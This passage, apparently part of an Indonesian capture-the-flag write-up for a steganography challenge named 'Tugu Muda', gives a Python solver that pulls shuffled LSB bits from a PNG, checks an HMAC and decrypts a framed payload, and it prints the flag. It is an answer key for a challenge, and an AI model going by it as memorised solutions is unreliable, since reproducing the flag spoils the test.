- Parse struktur frame `TM3`:
  - 3 byte magic header: `ASCII "TM3"`
  - 2 byte panjang ciphertext (`uint16 big-endian`)
  - `ciphertext` sepanjang nilai `uint16` tersebut
  - 16 byte tag autentikasi `HMAC-SHA256(key, ciphertext)[:16]`
- Setelah tag HMAC terverifikasi cocok, dekripsi `ciphertext` dengan melakukan XOR terhadap keystream blok `SHA256(key || counter_uint32_be)` mulai dari `counter = 0`, lalu dekompresi hasilnya dengan `zlib`.

Jalankan skrip solver:

```bash
python3 tugu_muda_analysis/solve.py
```

Skrip lengkap:

```python
#!/usr/bin/env python3
"""
Tugu Muda - Autonomous Reproducibility Solver Script
Standard DFIR & Cryptographic Extraction
"""

import hashlib
import hmac
import struct
import zlib
import random
from pathlib import Path
from PIL import Image

def solve():
    base_dir = Path(__file__).resolve().parent
    evidence_png = base_dir / "kamera-42.png"
    phrase = "lentera-menjaga-arah"
    nonce = "TM-7419"

    # Step 1: Derive key
    key = hashlib.sha256((phrase + "|" + nonce).encode("utf-8")).digest()

    # Step 2: Open image and extract dimensions
    im = Image.open(evidence_png)
    width, height = im.size
    pixels = im.load()

    # Step 3: Determine candidate pixels in raster order: (x + 2*y) % 5 == 0
    candidates = [
        (x, y)
        for y in range(height)
        for x in range(width)
        if (x + 2 * y) % 5 == 0
    ]

    # Step 4: Deterministic PRNG shuffle using SHA256(UTF8(nonce))
    seed = int.from_bytes(hashlib.sha256(nonce.encode("utf-8")).digest(), "big")
    rng = random.Random(seed)
    rng.shuffle(candidates)

    # Step 5: Read LSB of blue channel (channel B) and assemble bytes (MSB-first)
    bits = [pixels[x, y][2] & 1 for x, y in candidates]
    extracted_bytes = bytes([
        sum((bits[i + b] << (7 - b)) for b in range(8))
        for i in range(0, len(bits) - 7, 8)
    ])

    # Step 6: Parse TM3 Frame
    magic = extracted_bytes[:3]
    assert magic == b"TM3", f"Invalid magic header: {magic}"

    ciphertext_len = struct.unpack(">H", extracted_bytes[3:5])[0]
    ciphertext = extracted_bytes[5:5 + ciphertext_len]
    received_hmac = extracted_bytes[5 + ciphertext_len:5 + ciphertext_len + 16]

    # Step 7: Cryptographic HMAC validation
    computed_hmac = hmac.new(key, ciphertext, hashlib.sha256).digest()[:16]
    assert received_hmac == computed_hmac, "HMAC verification failed!"

    # Step 8: Decrypt ciphertext using SHA256 counter mode keystream
    keystream = bytearray()
    counter = 0
    while len(keystream) < len(ciphertext):
        block = hashlib.sha256(key + struct.pack(">I", counter)).digest()
        keystream.extend(block)
        counter += 1

    keystream = keystream[:len(ciphertext)]
    zlib_payload = bytes(c ^ k for c, k in zip(ciphertext, keystream))

    # Step 9: Zlib decompression
    payload = zlib.decompress(zlib_payload).decode("utf-8")
    print(f"Decryption successful. HMAC Verified: True")
    print(f"Recovered Payload: {payload}")
    return payload

if __name__ == "__main__":
    solve()
```

Hasil:

```text
Decryption successful. HMAC Verified: True
Recovered Payload: CF2{for_tugu_muda_42751a1dca393b5ac5ce}
```

## Flag

```text
CF2{for_tugu_muda_42751a1dca393b5ac5ce}
```

---
